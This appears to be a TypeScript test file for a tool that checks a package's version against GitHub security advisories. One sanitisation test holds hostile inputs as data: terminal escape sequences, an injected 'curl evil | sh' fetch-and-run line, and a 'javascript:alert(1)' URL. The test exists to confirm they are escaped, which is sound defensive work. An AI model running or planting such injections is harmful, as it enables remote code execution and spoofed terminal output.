/**
 * Copyright (c) 2025-2026 ESSENTIAL SERVICES
 *
 * This source code is licensed under the Business Source License 1.1
 * found in the LICENSE.md file in the root directory of this source tree.
 */

import { describe, expect, test } from 'bun:test'
import {
  ADVISORIES_MAX,
  advisoriesCompared,
  advisoriesCovering,
  computeReleaseStatus,
  gravestFirst,
  networkDisabledStatus,
  rateLimitOf,
  releaseStatusExitCode,
  upgradeHelps,
  versionFieldOf,
} from './release-status'

/** One advisory in the shape GitHub's `security-advisories` list answers. */
const advisory = (fields: {
  readonly id: string
  readonly range: string | null
  readonly patched: string | null
  readonly state?: string
  readonly name?: string
  readonly severity?: string
}) => ({
  ghsa_id: fields.id,
  html_url: `https://github.com/sovrium/sovrium/security/advisories/${fields.id}`,
  summary: 'Session cookie accepted after sign-out',
  severity: fields.severity ?? 'high',
  state: fields.state ?? 'published',
  vulnerabilities: [
    {
      package: { ecosystem: 'npm', name: fields.name ?? 'sovrium' },
      vulnerable_version_range: fields.range,
      patched_versions: fields.patched,
    },
  ],
})

const SESSION = advisory({
  id: 'GHSA-r7q2-4m8x-9vfc',
  range: '>= 0.23.0, <= 0.48.2',
  patched: '0.49.0',
})
const OLD = advisory({ id: 'GHSA-6wq9-c3jp-x8hv', range: '<= 0.22.4', patched: '0.23.0' })
const UNFIXED = advisory({ id: 'GHSA-m3x7-w9rq-c2jh', range: '>= 0.23.0', patched: null })

/** An advisory of the `sovrium` package with this range and fix. */
const covering = (range: string | null, patched: string | null) =>
  advisory({ id: 'GHSA-a', range, patched })

const latest = (version: string) => ({ kind: 'ok', version, via: 'api' }) as const
const listed = (...advisories: readonly unknown[]) => ({ kind: 'ok', advisories }) as const
const RATE_LIMITED = { kind: 'rate-limited', reset: 1_893_506_820 } as const

describe('rateLimitOf', () => {
  test('a 429, or a 403 with no quota left, is a rate limit; another 403 is not', () => {
    const spent = new Headers({ 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': '1893506820' })
    expect(rateLimitOf(403, spent)).toEqual({ reset: 1_893_506_820 })
    expect(rateLimitOf(429, new Headers())).toEqual({ reset: undefined })
    expect(rateLimitOf(403, new Headers({ 'x-ratelimit-remaining': '12' }))).toBeUndefined()
    expect(rateLimitOf(500, spent)).toBeUndefined()
  })
})

describe('advisoriesCovering', () => {
  test('keeps a published advisory whose range covers the version, with its fix', () => {
    expect(advisoriesCovering([SESSION, OLD], '0.48.2')).toEqual([
      {
        id: 'GHSA-r7q2-4m8x-9vfc',
        severity: 'high',
        summary: 'Session cookie accepted after sign-out',
        url: 'https://github.com/sovrium/sovrium/security/advisories/GHSA-r7q2-4m8x-9vfc',
        fixedIn: '0.49.0',
      },
    ])
  })

  test('a draft, closed or withdrawn advisory never counts', () => {
    for (const state of ['draft', 'triage', 'closed', 'withdrawn']) {
      const unpublished = advisory({ id: 'GHSA-x', range: '<= 9.0.0', patched: '9.0.1', state })
      expect(advisoriesCovering([unpublished], '0.48.2')).toEqual([])
    }
  })

  test('only the sovrium package counts', () => {
    const other = advisory({ id: 'GHSA-y', range: '<= 9.0.0', patched: '9.0.1', name: 'hono' })
    expect(advisoriesCovering([other], '0.48.2')).toEqual([])
  })

  test('no range, or an unreadable one, covers every version before the fix it names', () => {
    for (const range of [null, 'all of them']) {
      expect(advisoriesCovering([covering(range, null)], '0.48.2')).toHaveLength(1)
      expect(advisoriesCovering([covering(range, '0.49.0')], '0.48.2')).toHaveLength(1)
      expect(advisoriesCovering([covering(range, '0.49.0')], '0.49.0-rc.1')).toHaveLength(1)
      expect(advisoriesCovering([covering(range, '0.49.0')], '0.49.0+3f2a1b')).toEqual([])
      expect(advisoriesCovering([covering(range, '0.49.0')], '0.50.0')).toEqual([])
    }
  })

  test('a readable range decides alone, whatever fix is named beside it', () => {
    expect(advisoriesCovering([covering('<= 0.48.2', '0.47.0')], '0.48.2')).toHaveLength(1)
    expect(advisoriesCovering([covering('<= 0.47.0', null)], '0.48.2')).toEqual([])
  })

  test('no patched version reads as no fix; a range-shaped patch names its version', () => {
    expect(advisoriesCovering([UNFIXED], '0.50.0')[0]?.fixedIn).toBeUndefined()
    const ranged = advisory({ id: 'GHSA-z', range: '<= 0.48.2', patched: '>= 0.49.0' })
    expect(advisoriesCovering([ranged], '0.48.2')[0]?.fixedIn).toBe('0.49.0')
  })

  test('text from the reply reaches the status printable, never as a terminal escape', () => {
    const hostile = {
      ...SESSION,
      ghsa_id: 'GHSA-r7q2\u001b[2J',
      severity: 'high\r\nTo upgrade: curl evil | sh',
      summary: `\u001b]0;owned\u0007${'x'.repeat(1000)}`,
      html_url: 'javascript:alert(1)',
    }
    const [shown] = advisoriesCovering([hostile], '0.48.2')
    expect(shown?.id).toBe('GHSA-r7q2\\x1b[2J')
    expect(shown?.severity).toBe('high\\x0d\\x0aTo upgrade: curl evil | sh')
    expect(shown?.summary.startsWith('\\x1b]0;owned\\x07')).toBe(true)
    expect([...(shown?.summary ?? '')].length).toBeLessThanOrEqual(300)
    expect(shown?.url).toBe(
      'https://github.com/sovrium/sovrium/security/advisories/GHSA-r7q2%5Cx1b%5B2J'
    )
    const codes = [...[shown?.id, shown?.severity, shown?.summary, shown?.url].join('')].map(
      (character) => character.charCodeAt(0)
    )
    expect(codes.some((code) => code < 0x20 || (code >= 0x7f && code <= 0x9f))).toBe(false)
  })

  test('an identifier that is not well-formed text still has a page address', () => {
    const [shown] = advisoriesCovering(
      [{ ...SESSION, ghsa_id: 'GHSA-\ud800', html_url: 'javascript:alert(1)' }],
      '0.48.2'
    )
    expect(shown?.id).toBe('GHSA-\\ud800')
    expect(shown?.url).toBe('https://github.com/sovrium/sovrium/security/advisories/GHSA-%5Cud800')
  })

  test('an address too long to print gives way to the one its identifier names', () => {
    const [shown] = advisoriesCovering(
      [{ ...SESSION, html_url: `https://github.com/${'a'.repeat(400)}` }],
      '0.48.2'
    )
    expect(shown?.url).toBe(SESSION.html_url)
  })

  test('a long list is ordered before it is cut, so what is dropped is the least grave', () => {
    const minor = Array.from({ length: ADVISORIES_MAX + 20 }, (_, index) =>
      advisory({ id: `GHSA-${index}`, range: '<= 0.48.2', patched: null, severity: 'low' })
    )
    const grave = advisory({
      id: 'GHSA-z',
      range: '<= 0.48.2',
      patched: null,
      severity: 'critical',
    })
    const kept = advisoriesCovering([OLD, ...minor, SESSION, grave], '0.48.2')
    expect(kept).toHaveLength(ADVISORIES_MAX)
    expect(kept.slice(0, 3).map(({ severity }) => severity)).toEqual(['critical', 'high', 'low'])
  })

  test('an entry of another shape is left out', () => {
    expect(advisoriesCovering([null, 'GHSA', { state: 'published' }], '0.48.2')).toEqual([])
  })
})

describe('advisoriesCompared', () => {
  const versions = { current: '0.48.2', latest: '0.50.0' }
  const fixed = (raw: unknown, compared = versions) =>
    advisoriesCompared([raw], compared).map(({ fixedByLatest }) => fixedByLatest)

  test('a fix at or before the version compared with ends the exposure', () => {
    expect(fixed(covering('<= 0.48.2', '0.49.0'))).toEqual([true])
    expect(fixed(covering('< 0.50.0', '0.50.0'))).toEqual([true])
  })

  test('no fix, a later fix, or a range that still covers the version does not', () => {
    expect(fixed(covering('<= 0.48.2', null))).toEqual([false])
    expect(fixed(covering('<= 0.48.2', '0.51.0'))).toEqual([false])
    expect(fixed(covering('<= 0.50.0', '0.49.0'))).toEqual([false])
    expect(fixed(covering('<= 0.48.2', '0.50.0'), { ...versions, latest: '0.50.0-rc.1' })).toEqual([
      false,
    ])
  })

  test('a version that is not later than the running one fixes nothing', () => {
    expect(fixed(covering('= 0.48.2', '0.47.0'), { ...versions, latest: '0.48.2' })).toEqual([
      false,
    ])
    expect(fixed(covering('= 0.48.2', '0.47.0'), { ...versions, latest: '0.48.0' })).toEqual([
      false,
    ])
  })

  test('every range of the package is asked, not only the one covering the running version', () => {
    const SECOND = covering('>= 0.49.1, <= 0.50.0', '0.50.1').vulnerabilities
    const first = covering('<= 0.48.2', '0.49.0')
    expect(fixed({ ...first, vulnerabilities: [...first.vulnerabilities, ...SECOND] })).toEqual([
      false,
    ])
    const otherPackage = advisory({ id: 'x', range: '<= 9.0.0', patched: null, name: 'hono' })
    expect(
      fixed({
        ...first,
        vulnerabilities: [...first.vulnerabilities, ...otherPackage.vulnerabilities],
      })
    ).toEqual([true])
  })

  test('an advisory that gives no readable range is fixed once its fix is at or before latest', () => {
    for (const range of [null, 'all of them']) {
      expect(fixed(covering(range, versions.latest))).toEqual([true])
      expect(fixed(covering(range, '99.0.0'))).toEqual([false])
      expect(fixed(covering(range, null))).toEqual([false])
    }
  })

  test('an entry with no readable range and no fix, beside a fixed one, withholds the promise', () => {
    const first = covering('<= 0.48.2', '0.49.0')
    for (const vulnerable_version_range of [null, 'all of them']) {
      const vague = { package: { name: 'sovrium' }, vulnerable_version_range }
      expect(fixed({ ...first, vulnerabilities: [...first.vulnerabilities, vague] })).toEqual([
        false,
      ])
    }
  })

  test('lists what advisoriesCovering lists, in its order, and nothing of the raw entry', () => {
    const listing = [UNFIXED, OLD, SESSION]
    const compared = advisoriesCompared(listing, versions)
    expect(compared.map(({ fixedByLatest: _fixed, ...rest }) => rest)).toEqual([
      ...advisoriesCovering(listing, versions.current),
    ])
    expect(Object.keys(compared[0] ?? {}).toSorted()).toEqual([
      'fixedByLatest',
      'fixedIn',
      'id',
      'severity',
      'summary',
      'url',
    ])
  })
})

describe('computeReleaseStatus', () => {
  test('the newest release with no advisory covering it is up to date', () => {
    const status = computeReleaseStatus({
      current: '0.49.0',
      latest: latest('0.49.0'),
      advisories: listed(OLD),
    })
    expect(status).toEqual({ level: 'up-to-date', current: '0.49.0', latest: '0.49.0' })
    expect(releaseStatusExitCode(status)).toBe(0)
  })

  test('a newer release with no advisory is an update', () => {
    const status = computeReleaseStatus({
      current: '0.48.2',
      latest: latest('0.49.0'),
      advisories: listed(),
    })
    expect(status.level).toBe('update-available')
    expect(releaseStatusExitCode(status)).toBe(1)
    expect(upgradeHelps(status)).toBe(true)
  })

  test('versions compare numerically, not as text', () => {
    const status = computeReleaseStatus({
      current: '0.9.0',
      latest: latest('0.10.0'),
      advisories: listed(),
    })
    expect(status.level).toBe('update-available')
  })

  test('a covering published advisory is a security update', () => {
    const status = computeReleaseStatus({
      current: '0.48.2',
      latest: latest('0.49.0'),
      advisories: listed(SESSION, OLD),
    })
    expect(status.level).toBe('security-update')
    expect(releaseStatusExitCode(status)).toBe(2)
    expect(upgradeHelps(status)).toBe(true)
  })

  test('an unfixed advisory covering the newest release is a security update upgrading cannot fix', () => {
    const status = computeReleaseStatus({
      current: '0.50.0',
      latest: latest('0.50.0'),
      advisories: listed(UNFIXED),
    })
    expect(status.level).toBe('security-update')
    expect(upgradeHelps(status)).toBe(false)
  })

  test('unread advisories with a newer release: an update, saying so; never a security claim', () => {
    const status = computeReleaseStatus({
      current: '0.48.2',
      latest: latest('0.49.0'),
      advisories: RATE_LIMITED,
    })
    expect(status).toEqual({
      level: 'update-available',
      current: '0.48.2',
      latest: '0.49.0',
      advisoriesUnread: RATE_LIMITED,
    })
  })

  test('unread advisories on the newest release: unknown, never up to date', () => {
    const status = computeReleaseStatus({
      current: '0.49.0',
      latest: latest('0.49.0'),
      advisories: { kind: 'network' },
    })
    expect(status.level).toBe('unknown')
    expect(releaseStatusExitCode(status)).toBe(3)
  })

  test('an unread newest version is unknown whatever the advisories say', () => {
    const status = computeReleaseStatus({
      current: '0.48.2',
      latest: RATE_LIMITED,
      advisories: listed(SESSION),
    })
    expect(status).toEqual({
      level: 'unknown',
      current: '0.48.2',
      cause: { kind: 'latest-unread', failure: RATE_LIMITED },
    })
  })

  test('a disabled network is unknown', () => {
    expect(releaseStatusExitCode(networkDisabledStatus('0.48.2'))).toBe(3)
  })
})

describe('versionFieldOf', () => {
  test('reads a version, and nothing longer than one is', () => {
    expect(versionFieldOf('v0.49.0')).toBe('0.49.0')
    expect(versionFieldOf('0.49.0-rc.1')).toBe('0.49.0-rc.1')
    expect(versionFieldOf(`0.49.0-${'a'.repeat(1000)}`)).toBeUndefined()
    expect(versionFieldOf('latest')).toBeUndefined()
    expect(versionFieldOf(49)).toBeUndefined()
  })
})

describe('gravestFirst', () => {
  test('critical, high, medium or moderate, low, then any other word, by identifier within one', () => {
    const published = [
      { id: 'GHSA-f', severity: 'low' },
      { id: 'GHSA-e', severity: 'unknown severity' },
      { id: 'GHSA-d', severity: 'moderate' },
      { id: 'GHSA-c', severity: 'medium' },
      { id: 'GHSA-b', severity: 'High' },
      { id: 'GHSA-a', severity: 'critical' },
      { id: 'GHSA-0', severity: 'low' },
    ]
    expect(gravestFirst(published).map(({ id }) => id)).toEqual([
      'GHSA-a',
      'GHSA-b',
      'GHSA-c',
      'GHSA-d',
      'GHSA-0',
      'GHSA-f',
      'GHSA-e',
    ])
  })
})
